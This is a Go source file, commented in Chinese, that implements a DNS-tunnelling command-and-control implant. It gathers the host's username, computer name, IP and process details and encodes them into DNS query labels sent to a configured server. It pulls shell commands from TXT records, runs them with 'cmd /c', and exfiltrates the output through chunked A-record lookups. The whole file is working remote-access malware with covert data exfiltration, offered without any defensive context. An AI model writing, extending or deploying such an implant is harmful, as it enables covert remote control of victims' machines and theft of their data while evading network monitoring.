package main

import (
	"bytes"
	"dns/utils"
	"encoding/binary"
	"encoding/json"
	"fmt"
	"github.com/miekg/dns"
	"log"
	"math/rand/v2"
	"net"
	"os"
	"os/exec"
	"strings"
	"time"
)

const (
	maxdns           = 253 // DNS域名最大长度
	SIGNAL_EXIT      = 0xFF
	SIGNAL_RETRY     = 0xFE
	SIGNAL_SUCCESS   = 0xFD
	SIGNAL_DONOTHING = 0x01
	SIGNAL_CMD_SHELL = 0x02
)

type BeaconConfig struct {
	Sleep   int32
	Jitter  int32
	Domains string
	Server  string
	PORT    int
}

type HeartBeat struct {
	BeaconId    int32  `json:"beacon_id"`
	Sleep       int32  `json:"sleep"`
	Jitter      int32  `json:"jitter"`
	PID         int32  `json:"pid"`
	ACP         int32  `json:"acp"`
	InternalIP  int32  `json:"internal_ip"`
	Computer    string `json:"computer"`
	Username    string `json:"username"`
	ProcessName string `json:"process_name"`
}

var beaconProfile = BeaconConfig{
	Sleep:   5,
	Jitter:  2,
	Domains: "1.example.com",
	Server:  "192.168.3.1:8080",
}

var heartBeat = HeartBeat{
	BeaconId:    rand.Int32(),
	Sleep:       beaconProfile.Sleep,
	Jitter:      beaconProfile.Jitter,
	PID:         int32(os.Getpid()),
	ACP:         utils.GetCodePageANSI(),
	InternalIP:  int32(utils.GetInternalIp()),
	Computer:    utils.GetComputerName(),
	Username:    utils.GetUsername(),
	ProcessName: utils.GetProcessName(),
}

func main() {

	var output string
	domain := fmt.Sprintf("%x.%s", heartBeat.BeaconId, beaconProfile.Domains)

	// 发生心跳包
	data, err := json.Marshal(heartBeat)
	if err != nil {
		log.Fatalf("marshal heartbeat: %v", err)
	}
	DNSPut("www", domain, beaconProfile.Server, data)

	for {
		// 获取任务
		signal, taskData := DNSGet_TXT("api", domain, beaconProfile.Server)

		// 执行任务
		switch signal {
		case SIGNAL_CMD_SHELL:
			cmd := exec.Command("cmd", "/c", string(taskData))
			var outBuf, errBuf bytes.Buffer
			cmd.Stdout = &outBuf
			cmd.Stderr = &errBuf
			err = cmd.Run()

			// 获取输出
			output = outBuf.String()
			println(output)
			if output == "" {
				output = errBuf.String()
			}

			if err != nil && output == "" {
				output = err.Error()
			}
		}

		// 回传结果
		DNSPut("post", domain, beaconProfile.Server, []byte(output))

		// 休眠
		time.Sleep(5 * time.Second)

	}
}

// 将数据通过DNS协议发送
func DNSPut(typeStr, domain, server string, buffer []byte) {
	sent := 0
	length := len(buffer)
	reqno := 0
	var c2domain string
	// 生成随机nonce
	nonce := rand.Uint32() | (rand.Uint32() << 16)

	// 初始查询，包含数据长度信息
	firstDomain := fmt.Sprintf("%s.1.%x.%02x%x.%s", typeStr, length, reqno, nonce, domain)
	fmt.Println(firstDomain)
	channelLookupRetry_A(firstDomain, server, 100)
	reqno++

	// 循环发送所有数据
	for sent < length {
		maybe := 0

		// 尝试发送104字节 (26个4字节块)
		if (maybe == 0) && (sent+104) <= length {
			dataz := make([]uint32, 26)
			for i := 0; i < 26; i++ {
				start := sent + i*4
				dataz[i] = binary.BigEndian.Uint32(buffer[start : start+4])
			}
			c2domain = fmt.Sprintf("%s.4.%08x%08x%08x%08x%08x.%08x%08x%08x%08x%08x%08x%08x.%08x%08x%08x%08x%08x%08x%08x.%08x%08x%08x%08x%08x%08x%08x.%02x%x.%s",
				typeStr, dataz[0], dataz[1], dataz[2], dataz[3], dataz[4],
				dataz[5], dataz[6], dataz[7], dataz[8], dataz[9], dataz[10], dataz[11],
				dataz[12], dataz[13], dataz[14], dataz[15], dataz[16], dataz[17], dataz[18], dataz[19],
				dataz[20], dataz[21], dataz[22], dataz[23], dataz[24], dataz[25],
				reqno, nonce, domain)
			if len(c2domain) <= maxdns {
				maybe = 104
			}
		}

		// 尝试发送84字节 (21个4字节块)
		if (maybe == 0 || len(c2domain) >= maxdns) && (sent+84) <= length {
			dataz := make([]uint32, 21)
			for i := 0; i < 21; i++ {
				start := sent + i*4
				dataz[i] = binary.BigEndian.Uint32(buffer[start : start+4])
			}
			c2domain = fmt.Sprintf("%s.3.%08x%08x%08x%08x%08x%08x%08x.%08x%08x%08x%08x%08x%08x%08x.%08x%08x%08x%08x%08x%08x%08x.%02x%x.%s",
				typeStr, dataz[0], dataz[1], dataz[2], dataz[3], dataz[4], dataz[5], dataz[6],
				dataz[7], dataz[8], dataz[9], dataz[10], dataz[11], dataz[12], dataz[13],
				dataz[14], dataz[15], dataz[16], dataz[17], dataz[18], dataz[19], dataz[20],
				reqno, nonce, domain)
			if len(c2domain) <= maxdns {
				maybe = 84
			}
		}

		// 尝试发送56字节 (14个4字节块)
		if (maybe == 0 || len(c2domain) >= maxdns) && (sent+56) <= length {
			dataz := make([]uint32, 14)
			for i := 0; i < 14; i++ {
				start := sent + i*4
				dataz[i] = binary.BigEndian.Uint32(buffer[start : start+4])
			}
			c2domain = fmt.Sprintf("%s.2.%08x%08x%08x%08x%08x%08x%08x.%08x%08x%08x%08x%08x%08x%08x.%02x%x.%s",
				typeStr, dataz[0], dataz[1], dataz[2], dataz[3], dataz[4], dataz[5], dataz[6],
				dataz[7], dataz[8], dataz[9], dataz[10], dataz[11], dataz[12], dataz[13],
				reqno, nonce, domain)
			if len(c2domain) <= maxdns {
				maybe = 56
			}
		}

		// 尝试发送48字节 (12个4字节块)
		if (maybe == 0 || len(c2domain) >= maxdns) && (sent+48) <= length {
			dataz := make([]uint32, 12)
			for i := 0; i < 12; i++ {
				start := sent + i*4
				dataz[i] = binary.BigEndian.Uint32(buffer[start : start+4])
			}
			c2domain = fmt.Sprintf("%s.2.%08x%08x%08x%08x%08x%08x.%08x%08x%08x%08x%08x%08x.%02x%x.%s",
				typeStr, dataz[0], dataz[1], dataz[2], dataz[3], dataz[4], dataz[5],
				dataz[6], dataz[7], dataz[8], dataz[9], dataz[10], dataz[11],
				reqno, nonce, domain)
			if len(c2domain) <= maxdns {
				maybe = 48
			}
		}

		// 尝试发送40字节 (10个4字节块)
		if (maybe == 0 || len(c2domain) >= maxdns) && (sent+40) <= length {
			dataz := make([]uint32, 10)
			for i := 0; i < 10; i++ {
				start := sent + i*4
				dataz[i] = binary.BigEndian.Uint32(buffer[start : start+4])
			}
			c2domain = fmt.Sprintf("%s.2.%08x%08x%08x%08x%08x.%08x%08x%08x%08x%08x.%02x%x.%s",
				typeStr, dataz[0], dataz[1], dataz[2], dataz[3], dataz[4],
				dataz[5], dataz[6], dataz[7], dataz[8], dataz[9],
				reqno, nonce, domain)
			if len(c2domain) <= maxdns {
				maybe = 40
			}
		}

		// 尝试发送28字节 (7个4字节块)
		if (maybe == 0 || len(c2domain) >= maxdns) && (sent+28) <= length {
			dataz := make([]uint32, 7)
			for i := 0; i < 7; i++ {
				start := sent + i*4
				dataz[i] = binary.BigEndian.Uint32(buffer[start : start+4])
			}
			c2domain = fmt.Sprintf("%s.1.%08x%08x%08x%08x%08x%08x%08x.%02x%x.%s",
				typeStr, dataz[0], dataz[1], dataz[2], dataz[3], dataz[4], dataz[5], dataz[6],
				reqno, nonce, domain)
			if len(c2domain) <= maxdns {
				maybe = 28
			}
		}

		// 尝试发送24字节 (6个4字节块)
		if (maybe == 0 || len(c2domain) >= maxdns) && (sent+24) <= length {
			dataz := make([]uint32, 6)
			for i := 0; i < 6; i++ {
				start := sent + i*4
				dataz[i] = binary.BigEndian.Uint32(buffer[start : start+4])
			}
			c2domain = fmt.Sprintf("%s.1.%08x%08x%08x%08x%08x%08x.%02x%x.%s",
				typeStr, dataz[0], dataz[1], dataz[2], dataz[3], dataz[4], dataz[5],
				reqno, nonce, domain)
			if len(c2domain) <= maxdns {
				maybe = 24
			}
		}

		// 尝试发送20字节 (5个4字节块)
		if (maybe == 0 || len(c2domain) >= maxdns) && (sent+20) <= length {
			dataz := make([]uint32, 5)
			for i := 0; i < 5; i++ {
				start := sent + i*4
				dataz[i] = binary.BigEndian.Uint32(buffer[start : start+4])
			}
			c2domain = fmt.Sprintf("%s.1.%08x%08x%08x%08x%08x.%02x%x.%s",
				typeStr, dataz[0], dataz[1], dataz[2], dataz[3], dataz[4],
				reqno, nonce, domain)
			if len(c2domain) <= maxdns {
				maybe = 20
			}
		}

		// 尝试发送16字节 (4个4字节块)
		if (maybe == 0 || len(c2domain) >= maxdns) && (sent+16) <= length {
			dataz := make([]uint32, 4)
			for i := 0; i < 4; i++ {
				start := sent + i*4
				dataz[i] = binary.BigEndian.Uint32(buffer[start : start+4])
			}
			c2domain = fmt.Sprintf("%s.1.%08x%08x%08x%08x.%02x%x.%s",
				typeStr, dataz[0], dataz[1], dataz[2], dataz[3],
				reqno, nonce, domain)
			if len(c2domain) <= maxdns {
				maybe = 16
			}
		}

		// 尝试发送12字节 (3个4字节块)
		if (maybe == 0 || len(c2domain) >= maxdns) && (sent+12) <= length {
			dataz := make([]uint32, 3)
			for i := 0; i < 3; i++ {
				start := sent + i*4
				dataz[i] = binary.BigEndian.Uint32(buffer[start : start+4])
			}
			c2domain = fmt.Sprintf("%s.1.%08x%08x%08x.%02x%x.%s",
				typeStr, dataz[0], dataz[1], dataz[2],
				reqno, nonce, domain)
			if len(c2domain) <= maxdns {
				maybe = 12
			}
		}

		// 尝试发送8字节 (2个4字节块)
		if (maybe == 0 || len(c2domain) >= maxdns) && (sent+8) <= length {
			dataz := make([]uint32, 2)
			for i := 0; i < 2; i++ {
				start := sent + i*4
				dataz[i] = binary.BigEndian.Uint32(buffer[start : start+4])
			}
			c2domain = fmt.Sprintf("%s.1.%08x%08x.%02x%x.%s",
				typeStr, dataz[0], dataz[1],
				reqno, nonce, domain)
			if len(c2domain) <= maxdns {
				maybe = 8
			}
		}

		// 尝试发送4字节 (1个4字节块)
		if maybe == 0 || len(c2domain) >= maxdns {
			// 处理可能的不完整数据
			var data uint32
			remaining := length - sent

			if remaining >= 4 {
				data = binary.BigEndian.Uint32(buffer[sent : sent+4])
			} else {
				// 数据不足4字节，需要填充
				temp := make([]byte, 4)
				copy(temp, buffer[sent:])
				data = binary.BigEndian.Uint32(temp)
			}

			c2domain = fmt.Sprintf("%s.1.%08x.%02x%x.%s", typeStr, data, reqno, nonce, domain)
			if len(c2domain) <= maxdns {
				maybe = min(4, remaining) // 发送实际剩余字节数
			}
		}

		// 执行DNS查询
		signal := channelLookupRetry_A(c2domain, server, 100)
		if signal != SIGNAL_EXIT {
			sent += maybe
			reqno++
		}
	}
}

func DNSGet_TXT(typeStr, domain, server string) (uint8, []byte) {
	reqno := 0
	var (
		c2domain string
		signal   uint8
	)
	// 生成随机nonce
	nonce := rand.Uint32() | (rand.Uint32() << 16)
	c2domain = fmt.Sprintf("%s.%x%x.%s", typeStr, reqno, nonce, domain)
	signal = channelLookupRetry_A(c2domain, server, 100)

	m := new(dns.Msg)
	m.SetQuestion(dns.Fqdn(c2domain), dns.TypeTXT)
	m.RecursionDesired = true

	co, err := net.Dial("udp", server)
	if err != nil {
		return SIGNAL_DONOTHING, nil
	}
	defer co.Close()
	co.SetDeadline(time.Now().Add(5 * time.Second))

	dnsConn := &dns.Conn{Conn: co, UDPSize: 4096}
	if err := dnsConn.WriteMsg(m); err != nil {
		return SIGNAL_DONOTHING, nil
	}
	r, err := dnsConn.ReadMsg()
	if err != nil {
		return SIGNAL_DONOTHING, nil
	}
	var sb strings.Builder
	for _, ans := range r.Answer {
		if t, ok := ans.(*dns.TXT); ok {
			for _, s := range t.Txt {
				sb.WriteString(s)
			}
		}
	}
	return signal, []byte(sb.String())
}

// 发送A记录查询，有重试机制
func channelLookupRetry_A(domain, dnsServer string, retry int) uint8 {
	for i := 0; i < retry; i++ {
		if signal := sendA(domain, dnsServer); signal != SIGNAL_RETRY {
			return signal
		}
		time.Sleep(5 * time.Second)
	}
	return SIGNAL_EXIT
}

// sendA 成功返回 0x00~0xFC；网络层失败返回 SIGNAL_RETRY
func sendA(domain, server string) uint8 {
	// 创建一个新的 DNS 消息对象
	m := new(dns.Msg)
	// 设置查询的域名和类型为 A 记录
	m.SetQuestion(dns.Fqdn(domain), dns.TypeA)
	// 启用递归查询
	m.RecursionDesired = true

	// 1. 建立 UDP 连接（仅本地建套接字，无网络流量）
	// 尝试连接到指定的 DNS 服务器
	co, err := net.Dial("udp", server)
	if err != nil {
		return SIGNAL_RETRY
	}
	defer co.Close() // 确保函数返回前关闭连接

	// 2. 给整个连接加超时
	// 设置读写超时时间为 5 秒
	if err := co.SetDeadline(time.Now().Add(5 * time.Second)); err != nil {
		return SIGNAL_RETRY
	}

	// 创建 DNS 连接对象，设置 UDP 缓冲区大小为 4096
	dnsConn := &dns.Conn{Conn: co, UDPSize: 4096}

	// 3. 发送 DNS 查询消息
	if err := dnsConn.WriteMsg(m); err != nil {
		return SIGNAL_RETRY
	}

	// 4. 接收 DNS 响应消息
	r, err := dnsConn.ReadMsg()
	if err != nil {
		return SIGNAL_RETRY
	}

	// 5. 打印第一条 A 记录
	// 遍历响应中的所有答案
	for _, ans := range r.Answer {
		// 检查是否为 A 记录类型
		if a, ok := ans.(*dns.A); ok {
			// 获取 IP 地址的最后一个字节作为信号
			signal := a.A.To4()[3] // *** 取最后一个字节 ***
			fmt.Printf("%s  ->  %s  signal=%d(0x%02X)\n", domain, a.A.String(), signal, signal)
			return signal
		}
	}
	return SIGNAL_RETRY // 没有A记录也返回重试信号
}
